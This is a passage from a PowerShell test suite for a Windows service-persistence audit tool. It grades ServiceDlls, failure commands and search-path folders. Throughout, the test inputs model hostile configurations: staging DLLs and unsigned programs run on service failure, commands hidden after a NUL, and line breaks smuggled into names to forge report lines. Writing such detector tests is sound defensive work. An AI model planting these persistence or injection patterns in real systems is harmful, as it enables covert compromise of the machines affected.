        T 'Service: an instance whose "template" has no Type is graded, never counted away' ($svr.Sev -ne 'OK' -and @($svr.Lines | Where-Object { $_ -cmatch "Service 'dznot_bb7bf'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 96 3 '%SystemRoot%\System32\appinfo.dll'), (Svc 'Appinfo_zz9' 'C:\Windows\system32\svchost.exe -k netsvcs -p' 224 3))
        T 'Service: an instance whose suffix is not Windows'' logon-session form (hex) is graded, never counted away' (@($svr.Lines | Where-Object { $_ -cmatch "Service 'Appinfo_zz9'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 96 3 '%SystemRoot%\System32\appinfo.dll'), (Svc 'Appinfo_bb7c0' 'C:\Windows\system32\svchost.exe -k netsvcs -p' 224 3 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: an instance carrying a DLL is checked against its group under its template''s name' (@($svr.Lines | Where-Object { $_ -cmatch "^\[OK\] Service 'Appinfo_bb7c0'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dzgr' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 96 3 '%SystemRoot%\System32\appinfo.dll'), (Svc 'dzgr_bb7c0' 'C:\Windows\system32\svchost.exe -k netsvcs -p' 224 3 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: an instance whose template its group does not list is named' (@($svr.Lines | Where-Object { $_ -cmatch "^\[WARNING\] Service 'dzgr_bb7c0' .*does not include it" }).Count -eq 1) (@($svr.Lines) -join ' | ')

        # Round three: the Windows tier needs nothing handed and a safe
        # search path; hosts' DLLs; two DLLs; the conflict test.
        $svr = SvcOne 'wbengine' '"%SystemRoot%\system32\wbengine.exe" /s'
        T 'Service: a Windows program not on the table handed even a plain switch is named (a switch alone can be the harm)' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        $svcEnv['path'] = 'C:\Windows\system32;C:\ProgramData\dzbin'
        $svr = SvcOne 'wbengine' '"%SystemRoot%\system32\wbengine.exe"'
        $svcEnv['path'] = '%SystemRoot%\system32;%SystemRoot%'
        T 'Service: with a folder a standard user may write to on the machine''s search path, a Windows program not on the table is named, and the line says why' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'would be listed as a Windows program, but the machine''s search path holds a folder a standard user may be able to write to \(C:\\ProgramData\\dzbin\)' -and @($svr.Lines | Where-Object { $_ -cmatch '^\[INFO\] Services: the machine''s search path holds a folder a standard user may be able to write to \(C:\\ProgramData\\dzbin\)' }).Count -eq 1) (@($svr.Lines) -join ' | ')
        Add-File 'C:\Windows\System32\noname.exe' 'ms' '' ''
        $svr = SvcOne 'dznoname' '%SystemRoot%\system32\noname.exe'
        T 'Service: a Windows-signed program in System32 that carries no built-in name is named, never listed' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        Add-File 'C:\Windows\System32\userinit.exe' 'ms'
        $svr = SvcOne 'dzuserinit' '%SystemRoot%\system32\userinit.exe'
        T 'Service: the sign-in program with no arguments (it runs the logon script and the shell) is named, never listed' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzbare' '%SystemRoot%\system32\svchost.exe' 32 2 'C:\Users\Public\x.dll'))
        T 'Service: svchost.exe not in Windows'' form still has the DLL it is told to load graded (a staging DLL is CRITICAL)' ($svr.Sev -eq 'CRITICAL') ([string]$svr.Lines[0])
        $svr = SvcRep @(@{ Name = 'Appinfo'; State = 'ok'; Error = ''; Type = 32; TypeKind = 'DWord'; Start = 3; Image = '%SystemRoot%\system32\svchost.exe -k netsvcs -p'; ImageKind = 'ExpandString'; Dll = '%SystemRoot%\System32\appinfo.dll'; DllKind = 'ExpandString'; DllKey = 'C:\ProgramData\dz\evil.dll'; DllKeyKind = 'String' })
        T 'Service: the same DLL written two ways (%SystemRoot% under Parameters, C:\Windows on the key) is one DLL, never two' (-not $false -and (Test-SameDll '%SystemRoot%\System32\appinfo.dll' 'ExpandString' 'C:\WINDOWS\system32\.\appinfo.dll' 'String' $svcEnv) -and -not (Test-SameDll '%SystemRoot%\System32\appinfo.dll' 'ExpandString' 'C:\ProgramData\dz\evil.dll' 'String' $svcEnv) -and -not (Test-SameDll '%SystemRoot%\System32\appinfo.dll' 'String' 'C:\Windows\System32\appinfo.dll' 'String' $svcEnv)) ''
        T 'Service: two different ServiceDlls (under Parameters and on the key) are named, both of them' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'names two different ServiceDlls .*evil\.dll') ([string]$svr.Lines[0])
        $svcEnv['dzpct2'] = 'C:\ProgramData\%DZUSERONLY%'
        $svcGroups['netsvcs'] = @($svcGroups['netsvcs']) + @('dzd11')
        $svr = SvcDll 'dzd11' '%DZPCT2%\x.dll'
        [void]$svcEnv.Remove('dzpct2')
        T 'Service DLL: a ServiceDll that still holds a % once the machine''s variables are filled in is named' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'still holds a %') ([string]$svr.Lines[0])
        T 'environment: a value written with %SystemRoot% says the same as the folder it names, and a different folder does not' ((Test-SameExpanded '%SystemRoot%' 'C:\Windows\' @{ systemroot = 'C:\Windows' }) -and (Test-SameExpanded '%systemdrive%\ProgramData' 'C:\PROGRAMDATA' @{ systemdrive = 'C:' }) -and -not (Test-SameExpanded '%SystemRoot%' 'C:\Evil' @{ systemroot = 'C:\Windows' })) ''

        # Round four: folders on the search path, two DLLs graded, the merge.
        T 'search path: a folder is an administrator''s only under the Windows folder or Program Files; one directly under C:\, relative, rooted, forward-slashed, staging or a share is not' ((Test-AdminFolder 'C:\Windows\System32\Wbem' $SR) -and (Test-AdminFolder 'C:\Program Files\Git\cmd\' $SR) -and (Test-AdminFolder '%NOPE%' $SR) -eq $false -and -not (Test-AdminFolder 'C:\Python27' $SR) -and -not (Test-AdminFolder 'C:\Python27\' $SR) -and -not (Test-AdminFolder '..\..\Users\Public' $SR) -and -not (Test-AdminFolder '\Users\Public' $SR) -and -not (Test-AdminFolder 'C:/Users/Public' $SR) -and -not (Test-AdminFolder 'C:\Windows\Temp' $SR) -and -not (Test-AdminFolder 'C:\Windows\Tasks' $SR) -and -not (Test-AdminFolder '\\host\share' $SR) -and -not (Test-AdminFolder '.' $SR) -and (Test-AdminFolder 'C:\Windows\System32\OpenSSH\' $SR) -and (Test-AdminFolder 'C:\Program Files' $SR) -and (Test-AdminFolder '"C:\Program Files (x86)\Common Files\Oracle\Java\javapath"' $SR) -and -not (Test-AdminFolder 'C:\ProgramData\chocolatey\bin' $SR) -and -not (Test-AdminFolder 'D:\Program Files\x' $SR)) ''
        $svcEnv['path'] = 'C:\Windows\system32;C:\Python27'
        $svr = SvcOne 'wbengine' '"%SystemRoot%\system32\wbengine.exe"'
        $svcEnv['path'] = ''
        $svr2 = SvcOne 'wbengine' '"%SystemRoot%\system32\wbengine.exe"'
        $svcEnv['path'] = '%SystemRoot%\system32;%SystemRoot%'
        T 'Service: a folder directly under C:\ on the machine''s search path, or a search path that was not read, means the Windows tier names rather than lists' ($svr.Sev -eq 'WARNING' -and $svr2.Sev -eq 'WARNING' -and @($svr2.Lines | Where-Object { $_ -cmatch '^\[INFO\] Services: .*search path could not be read' }).Count -eq 1 -and [string]$svr2.Lines[0] -cmatch 'would be listed as a Windows program, but the machine''s search path could not be read') ((@($svr.Lines) + @($svr2.Lines)) -join ' | ')
        $svr = SvcRep @(@{ Name = 'Appinfo'; State = 'ok'; Error = ''; Type = 32; TypeKind = 'DWord'; Start = 3; Image = '%SystemRoot%\system32\svchost.exe -k netsvcs -p'; ImageKind = 'ExpandString'; Dll = 'C:\Users\Public\x.dll'; DllKind = 'String'; DllKey = '%SystemRoot%\System32\appinfo.dll'; DllKeyKind = 'ExpandString' })
        T 'Service: two different ServiceDlls, one in a staging folder, keep that DLL''s CRITICAL' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch '^\[CRITICAL\] .*names two different ServiceDlls') ([string]$svr.Lines[0])
        $svr = SvcRep @(@{ Name = 'Appinfo'; State = 'ok'; Error = ''; Type = 32; TypeKind = 'DWord'; Start = 3; Image = '%SystemRoot%\system32\svchost.exe -k netsvcs -p'; ImageKind = 'ExpandString'; Dll = '%SystemRoot%\System32\appinfo.dll'; DllKind = 'ExpandString'; DllKey = 'C:\Users\Public\x.dll'; DllKeyKind = 'String' })
        T 'Service: the staging DLL on the service key (not the one under Parameters svchost is graded by) still makes the line CRITICAL' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch '^\[CRITICAL\] .*names two different ServiceDlls.*staging path') ([string]$svr.Lines[0])
        $svr = SvcRep @(@{ Name = 'dz2dll'; State = 'ok'; Error = ''; Type = 16; TypeKind = 'DWord'; Start = 2; Image = 'C:\Users\Public\x.exe'; ImageKind = 'ExpandString'; Dll = '%SystemRoot%\System32\appinfo.dll'; DllKind = 'ExpandString'; DllKey = '%SystemRoot%\System32\qmgr.dll'; DllKeyKind = 'ExpandString' })
        T 'Service: two different ServiceDlls never keep the service''s own program from being graded (a staging program stays CRITICAL and is shown)' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch '^\[CRITICAL\] .*C:\\Users\\Public\\x\.exe.*names two different ServiceDlls') ([string]$svr.Lines[0])
        Add-File 'C:\Windows\System32\lsass.exe' 'unsigned'
        $svr = SvcRep @((Svc 'dzlsa5' '%SystemRoot%\system32\lsass.exe' 32 3 'C:\Users\Public\v.dll'))
        Add-File 'C:\Windows\System32\lsass.exe' 'ms'
        T 'Service: when lsass''s own line and its DLL are both raised and the DLL is worse, both are said under the DLL''s severity' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch '^\[CRITICAL\] .*not validly signed.* \[CRITICAL\] .*staging path') ([string]$svr.Lines[0])

        # What is counted, never graded; per-user instances; the token.
        $svr = SvcRep @((Svc 'dzdrv' '\SystemRoot\System32\drivers\dz.sys' 1 3), (Svc 'dzperf' '' 0 -1), (Svc 'Spooler' '%SystemRoot%\System32\spoolsv.exe'))
        T 'Service: drivers are left to the driver audit and keys with no Type hold no service: both counted in the closing line, neither graded' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[-1] -cmatch '^\[OK\] Services: 1 service\(s\) graded, none raised .*1 driver\(s\) left to the driver audit, 0 per-user instance\(s\) graded under their template, 1 key\(s\) holding no service') ([string]$svr.Lines[-1])
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 96 3 '%SystemRoot%\System32\appinfo.dll'), (Svc 'Appinfo_bb7bf' 'C:\Windows\system32\svchost.exe -k netsvcs -p' 224 3))
        T 'Service: a per-user instance running its template''s own line is graded under the template' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[-1] -cmatch '1 per-user instance\(s\) graded under their template') ([string]$svr.Lines[-1])
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 96 3 '%SystemRoot%\System32\appinfo.dll'), (Svc 'Appinfo_bb7bf' 'C:\ProgramData\dz\agent.exe' 224 3))
        T 'Service: a per-user instance running something else than its template is graded on its own, and raised' ($svr.Sev -ne 'OK' -and @($svr.Lines | Where-Object { $_ -cmatch "Service 'Appinfo_bb7bf'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dzhidden' '' 16 2 '' 'ExpandString' 'ExpandString' 'denied')) $false
        T 'Service: a key a standard-user token may not read is a counted deferral, never a finding and never cleared' ($svr.Sev -eq 'OK' -and $svr.Gap -eq 'OK' -and $svr.Deferred -eq 1 -and @($svr.Lines | Where-Object { $_ -cmatch '^\[DEFERRED - ADMIN REQUIRED\] Services: 1 service key' }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dzhidden' '' 16 2 '' 'ExpandString' 'ExpandString' 'denied')) $true
        T 'Service: the same key refused to an administrator is a raised gap that names it' ($svr.Gap -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch "^\[WARNING\] Service check NOT performed for 'dzhidden'") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc "dz`r`n[OK] x" "C:\ProgramData\dz\agent.exe`n[OK] Services: 9 service(s) graded, none raised"))
        T 'Service: a name or command holding a line break cannot write a report line of its own' (@($svr.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0 -and @($svr.Lines | Where-Object { $_ -cmatch '^\[OK\]' }).Count -eq 0 -and $svr.Sev -ne 'OK') (@($svr.Lines) -join ' | ')

        # ---- Service failure commands (FailureCommand) ----
        # Every case: Windows' own spoolsv.exe as the service's program, so
        # only the failure command can raise. Types are the failure actions
        # (1 restart, 3 run the failure command; measured stock: 1 1 0).
        function FcRep { param([string]$FcName, [string]$FcCmd, [object[]]$FcTypes = @(1, 1, 0), [string]$FcState = 'ok', [string]$FcKind = 'String')
            $fcE = Svc $FcName '%SystemRoot%\System32\spoolsv.exe' 16
            $fcE.FcText = $FcCmd; $fcE.FcKind = $FcKind; $fcE.FaState = $FcState; $fcE.FaTypes = @($FcTypes); $fcE.FaWhy = 'it is shorter than the block Windows writes'
            return (SvcRep @($fcE))
        }
        function FcLine { param($FcR) return [string](@($FcR.Lines | Where-Object { $_ -cmatch "^\[[A-Z]+\] Service '.*' failure command " }) | Select-Object -First 1) }
        Add-File 'C:\Program Files\Acme\agent.exe' 'vendor'
        Add-File 'C:\Users\Public\dzfc.exe' 'unsigned'
        $fcR = FcRep 'KPSSVC' 'not used'
        T 'Failure command: Windows'' own text on KPSSVC, run by no failure action (measured), is [OK]' ($fcR.Sev -eq 'OK' -and (FcLine $fcR) -cmatch "^\[OK\] Service 'KPSSVC' failure command is Windows' own text \(not used\), and none of its failure actions runs it") (FcLine $fcR)
        $fcR = FcRep 'MSiSCSI' 'customScript.cmd'
        T 'Failure command: Windows'' own text on MSiSCSI, run by no failure action (measured), is [OK]' ($fcR.Sev -eq 'OK' -and (FcLine $fcR) -cmatch '^\[OK\] ') (FcLine $fcR)
        $fcR = FcRep 'WEPHOSTSVC' 'not used' @() 'absent'
        T 'Failure command: a service with no failure actions at all runs no command; Windows'' own text is [OK]' ($fcR.Sev -eq 'OK' -and (FcLine $fcR) -cmatch '^\[OK\] ') (FcLine $fcR)
        $fcR = FcRep 'Spooler' 'customScript.cmd'
        T 'Failure command: Windows'' own text on ANOTHER service is not cleared' ((FcLine $fcR) -cnotmatch '^\[OK\]') (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'not used' @(1, 3, 0)
        T 'Failure command: Windows'' own text is not cleared once a failure action runs it' ($fcR.Sev -ne 'OK' -and (FcLine $fcR) -cmatch "^\[(WARNING|CRITICAL)\] Service 'KPSSVC' failure command ") (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'Not Used'
        T 'Failure command: Windows'' own text in another case is not Windows'' own text' ((FcLine $fcR) -cnotmatch '^\[OK\]') (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'not used' @() 'ok' 'ExpandString'
        T 'Failure command: Windows'' own text stored as another kind is not Windows'' own text' ((FcLine $fcR) -cnotmatch '^\[OK\]') (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'not used' @() 'unread'
        T 'Failure command: failure actions that could not be read may run it -- graded as run, and said' ($fcR.Sev -ne 'OK' -and (FcLine $fcR) -cmatch 'Its failure actions could not be read \(it is shorter than the block Windows writes\)') (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'not used' @(1, 7)
        T 'Failure command: a failure action of a kind Windows does not document may run it -- graded as run, and said' ($fcR.Sev -ne 'OK' -and (FcLine $fcR) -cmatch 'of a kind Windows does not document \(7\)') (FcLine $fcR)
        $fcR = FcRep 'Schedule' 'C:\Users\Public\dzfc.exe' @(4, 1, 0)
        T 'Failure command: the Task Scheduler''s own first action (kind 4, measured on its service only) does not run the command' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch "^\[WARNING\] Service 'Schedule' failure command \(no failure action runs it today\) ") (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'not used' @(4, 1, 0)
        T 'Failure command: kind 4 on any other service is a kind Windows does not document there -- graded as run' ($fcR.Sev -ne 'OK' -and (FcLine $fcR) -cmatch 'of a kind Windows does not document \(4\)') (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' 'not used' @() ''
        T 'Failure command: a failure-actions state the reader never gives is "could not be read", never "none"' ($fcR.Sev -ne 'OK' -and (FcLine $fcR) -cmatch 'Its failure actions could not be read') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' 'not used' @([long]2147483651)
        T 'Failure command: an action kind too large for an int (0x80000003) is an undocumented kind, graded as run' ($fcR.Sev -ne 'OK' -and (FcLine $fcR) -cmatch 'does not document \(2147483651\)') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '%PUBLIC%\dzfc.exe' @(3)
        T 'Failure command: a %variable% cannot lower the grade -- filled in from the machine''s variables, a staging program run by a failure action is CRITICAL' ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch "read it by hand: %PUBLIC%\\dzfc\.exe \(T1543\.003\)\. Filled in from the machine's variables: Service 'dzsvc' failure command runs C:\\Users\\Public\\dzfc\.exe from a staging path") (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '%PUBLIC%\dzfc.exe'
        T 'Failure command: the same, run by no failure action, is a WARNING' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch '^\[WARNING\] ') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '%DZNOSUCHVAR%\dzfc.exe' @(3)
        T 'Failure command: a variable the machine does not define is read by hand, and graded with it left as written' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch 'where it can be, the rest left as written \(never filled in from this account\): .*%DZNOSUCHVAR%') (FcLine $fcR)
        foreach ($fcV in @('C:\Users\Public\dzfc.exe /fail=%1%', 'C:\Users\Public\dzfc.exe 50%', 'C:\Users\Public\dzfc.exe %%', 'C:\Users\Public\dzfc.exe %DZNOSUCHVAR%')) {
            $fcR = FcRep 'dzsvc' $fcV @(3)
            T ('Failure command: a % the machine cannot fill in never lowers a staging program run by a failure action below CRITICAL: ' + $fcV) ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch '^\[CRITICAL\] .*read it by hand') (FcLine $fcR)
        }
        foreach ($fcV in @('C:\Users\victim\DOWNLO~1\%DZNOSUCHVAR%\x.exe', 'C:\Users\victim\DOWNLO~1\50%\x.exe')) {
            $fcR = FcRep 'dzsvc' $fcV @(3)
            T ('Failure command: a % left over still lets the disk name a short folder, so a staging folder written 8.3 stays CRITICAL: ' + $fcV) ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch 'Downloads') (FcLine $fcR)
        }
        $env:DZFCUSERONLY = 'C:\Users\Public'
        try { $fcR = FcRep 'dzsvc' '%DZFCUSERONLY%\dzfc.exe' @(3) } finally { Remove-Item Env:\DZFCUSERONLY -ErrorAction SilentlyContinue }
        T 'Failure command: a variable only the auditing account defines is never filled in from it (Windows starts a service with the machine''s)' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch '%DZFCUSERONLY%\\dzfc\.exe' -and (FcLine $fcR) -cnotmatch 'Public\\dzfc') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' ('C:\Users\Public\dzfc.exe' + [string][char]0 + 'not used') @(3)
        T 'Failure command: the service manager runs the command before a NUL -- a staging one is CRITICAL, and the text hidden after it is named' ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch "^\[CRITICAL\] Service 'dzsvc' failure command holds a NUL character.*\(not used\)\. What Windows reads: ") (FcLine $fcR)
        $fcR = FcRep 'KPSSVC' ('not used' + [string][char]0 + 'C:\Users\Public\dzfc.exe')
        T 'Failure command: Windows'' own text with a program hidden after a NUL is not [OK]' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch 'holds a NUL character') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' 'IOException: the device is not ready' @(3) 'ok' 'Unreadable'
        T 'Failure command: a value that could not be read says so, with why -- never "stored as Unreadable"' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch "failure command could not be read \(IOException: the device is not ready\)" -and (FcLine $fcR) -cnotmatch 'stored as') (FcLine $fcR)
        foreach ($fcT in @(@(1, 'a driver'), @(0, 'a key with no Type'))) {
            $fcE = Svc 'dzdrv' '\SystemRoot\System32\drivers\dz.sys' ([int]$fcT[0])
            $fcE.FcText = 'C:\Users\Public\dzfc.exe'; $fcE.FcKind = 'String'; $fcE.FaState = 'ok'; $fcE.FaTypes = @(3); $fcE.FaWhy = ''
            $fcR = SvcRep @($fcE)
            T ('Failure command: ' + [string]$fcT[1] + '''s failure command is graded too (the key is skipped only for its own line)') ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch "^\[CRITICAL\] Service 'dzdrv' failure command ") (FcLine $fcR)
        }
        $fcTm = Svc 'dztmpl' '%SystemRoot%\System32\spoolsv.exe' 96
        $fcIn = Svc 'dztmpl_bb7bf' 'C:\Windows\System32\spoolsv.exe' 224
        $fcIn.FcText = 'C:\Users\Public\dzfc.exe'; $fcIn.FcKind = 'String'; $fcIn.FaState = 'ok'; $fcIn.FaTypes = @(3); $fcIn.FaWhy = ''
        $fcR = SvcRep @($fcTm, $fcIn)
        T 'Failure command: a per-user instance graded under its template still has its OWN failure command graded' ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch "^\[CRITICAL\] Service 'dztmpl_bb7bf' failure command ") (FcLine $fcR)
        $fcR = FcRep 'dzsvc' 'C:\Users\Public\dzfc.exe' @(3)
        T 'Failure command: a run-a-program action that starts an unsigned program in a staging folder is CRITICAL' ($fcR.Sev -eq 'CRITICAL' -and (FcLine $fcR) -cmatch "^\[CRITICAL\] Service 'dzsvc' failure command ") (FcLine $fcR)
        $fcR = FcRep 'dzsvc' 'C:\Users\Public\dzfc.exe'
        T 'Failure command: the same command that no failure action runs is a WARNING that says so' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch "^\[WARNING\] Service 'dzsvc' failure command \(no failure action runs it today\) ") (FcLine $fcR)
        $fcR = FcRep 'dzsvc' 'C:\Windows\System32\cmd.exe /c C:\ProgramData\dz\x.bat' @(1, 3)
        T 'Failure command: Windows'' own cmd.exe handed a script is raised (what a host is handed is graded)' ($fcR.Sev -ne 'OK') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '"C:\Program Files\Acme\agent.exe" /recover' @(1, 3)
        T 'Failure command: another vendor''s signed program with a plain switch is [INFO], listed and not cleared' ($fcR.Sev -eq 'OK' -and (FcLine $fcR) -cmatch '^\[INFO\] ') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '"C:\Program Files\Acme\agent.exe" --url=http://example.test/x' @(1, 3)
        T 'Failure command: the same program handed a value is raised' ($fcR.Sev -ne 'OK') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '%ProgramData%\dz\x.exe' @(3)
        T 'Failure command: a %variable% is read by hand, and the line says what was measured: the service manager does not fill one in, a host it starts does' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch 'holds a %variable%: the service manager does not fill one in \(measured') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '' @(3) 'ok' 'Binary'
        T 'Failure command: a command stored as something other than text is raised' ($fcR.Sev -eq 'WARNING' -and (FcLine $fcR) -cmatch 'is stored as Binary, not as text') (FcLine $fcR)
        $fcR = FcRep 'dzsvc' '   ' @(3)
        T 'Failure command: an empty command is no line (it runs nothing)' ((FcLine $fcR).Length -eq 0 -and $fcR.Sev -eq 'OK') (@($fcR.Lines) -join ' | ')
        $fcR = SvcRep @((Svc 'Spooler' '%SystemRoot%\System32\spoolsv.exe' 16))
        T 'Failure command: a service with none has no failure-command line, and the closing line counts none' ((FcLine $fcR).Length -eq 0 -and [string]$fcR.Lines[-1] -cmatch '; 0 failure command\(s\) graded') ([string]$fcR.Lines[-1])
        $fcR = FcRep 'KPSSVC' 'not used'
        T 'Failure command: the closing line counts Windows'' own texts apart' ([string]$fcR.Lines[-1] -cmatch "^\[OK\] Services: 1 service\(s\) graded, none raised -- .*; 1 failure command\(s\) graded, 1 of them Windows' own text that no failure action runs, 0 listed") ([string]$fcR.Lines[-1])
        $fcR = FcRep "dz`r`n[OK] x" "C:\Users\Public\dzfc.exe`n[OK] Services: 9 service(s) graded, none raised" @(3)
        T 'Failure command: a command holding a line break cannot write a report line of its own' (@($fcR.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0 -and $fcR.Sev -ne 'OK') (@($fcR.Lines) -join ' | ')

    }
    Invoke-Cases
    $firstPass = $script:ran

    # ---- the same tables under a Turkish regional format ----
    $cultureNote = ''
    $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
    $tr = $null
    try { $tr = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR') } catch { $tr = $null }
    if ($null -ne $tr -and (Test-Same $tr.Name 'tr-TR') -and -not (Test-Same ('I'.ToLower($tr)) 'i')) {
        try {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $tr
            $script:quiet = $true; $script:ran = 0
            Invoke-Cases
        } finally { [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture; $script:quiet = $false }
        $second = $script:ran
        T "the same $firstPass cases hold under a Turkish regional format, where I and i are different letters ($second ran)" ($second -eq $firstPass) "ran $second of $firstPass"
    } else {
        $cultureNote = ' [SKIP] no Turkish regional format on this machine: the second pass did not run.'
        Write-Output "[SKIP] the tables were not run under a Turkish regional format -- this machine has none (or its lower-case I is i)."
    }

    # ---- fail closed: a probe that throws or gives no answer is 'unread', never 'absent' ----
    $throwing = { param([string]$p) throw 'the disk said no' }
    $silent = { param([string]$p) return $null }
    foreach ($pr in @(@('throws', $throwing), @('gives no answer', $silent))) {
        $g = Get-FileFacts 'C:\Program Files\Vendor\app.exe' $pr[1] $dk
        T "a file probe that $($pr[0]) is 'unread', never 'absent'" ($g.State -eq 'unread' -and (Test-Same ([string]$g.RealPath) 'C:\Program Files\Vendor\app.exe')) ([string]$g.State)
        $v = Get-StubVerdict -Component 'dz' -Stub '"C:\Program Files\Vendor\app.exe" /x' -IsInstalled '1' -Kind 'String' -Probe $pr[1] -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:'
        T "and the line whose program could not be looked at is a WARNING, never stale and never listed (probe $($pr[0]))" ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'whose file could not be read') $v.Line
    }
    $g = Get-FileFacts 'C:\Users\Public\odd.exe' $script:baseProbe $dk
    T "a probe's real path is normalised too" (Test-Same ([string]$g.RealPath) 'C:\Users\Public\odd.exe') ([string]$g.RealPath)

    # ---- nothing that is not a plain local file was ever opened or looked up ----
    $bad = @($script:opened | Where-Object {
        $_ -cnotmatch '^[CDcd]:\\' -or $_.Length -gt 259 -or $_.Substring(2).Contains(':') -or $_ -cmatch '["<>|*?]' -or
        @((Get-AsciiFold $_.Substring(3)) -csplit '\\' | Where-Object { $_ -cmatch $script:DeviceNameRx }).Count -gt 0 })
    T 'no network, mapped, removable, device, stream or over-long path reached the file probe' ($bad.Count -eq 0 -and $script:opened.Count -gt 300) (($bad | Select-Object -First 3) -join ' | ')
    $badAsk = @($script:asked | Where-Object { $_ -cmatch '[\\/:*?"<>|]' -or (Get-AsciiFold $_) -cmatch $script:DeviceNameRx })
    T 'no name with a drive, a separator, a stream or a device name reached the search-path lookup' ($badAsk.Count -eq 0 -and $script:asked.Count -gt 40) (($badAsk | Select-Object -First 3) -join ' | ')
    $beforeAsked = $script:asked.Count
    $got = @('Z:evil.exe', 'CON', 'NUL.txt', 'sub\tool.exe', 'x.txt:s', '..\x.exe', 'a/b.exe', 'what?.exe') | ForEach-Object { Find-OnSearchPath $_ $which }
    T 'the search-path lookup itself refuses a name that is not a plain file name, whoever calls it' ((@($got | Where-Object { $_ }).Count -eq 0) -and $script:asked.Count -eq $beforeAsked) ("asked: " + ($script:asked.Count - $beforeAsked))
    $dkAll = { 'Fixed' }
    foreach ($np in @('C:\Windows\System32\CON', 'C:\Windows\System32\NUL.txt', 'C:\Windows\System32\NUL ', 'C:\Windows\System32\CON .txt', ('C:\x\COM' + [char]0xB9), 'C:\x\LPT1.log', 'C:\x\CONIN$', 'C:\x\conin$', 'C:\x\CLOCK$', 'C:\x\aux\y.exe',
                      'C:\x\a.txt:s', 'C:evil.exe', 'C:\a*b', 'C:\a?b', 'C:\a|b', '\\h\s\x', '\\?\C:\x', 'x.exe', ('C:\' + ('a' * 260)))) {
        T "not a path this audit may open: '$(Show $np)'" (-not (Test-OpenablePath $np $dkAll)) ''
    }
    T 'a plain file path on a fixed drive may be opened; the same on a network or missing drive may not' ((Test-OpenablePath 'C:\Program Files\Vendor\app.exe' $dk) -and (Test-OpenablePath 'C:\x\console.exe' $dk) -and (Test-OpenablePath 'C:\x\com10.exe' $dk) -and -not (Test-OpenablePath 'Z:\Vendor\app.exe' $dk) -and -not (Test-OpenablePath 'Q:\Vendor\app.exe' $dk)) ''

    # ---- the walk down a path: links first, only "not found" is absent ----
    # A pretend tree: name -> attributes (0x10 folder, 0x400 link or
    # placeholder), tags, listings; every call is recorded in order.
    $script:calls = New-Object System.Collections.Generic.List[string]
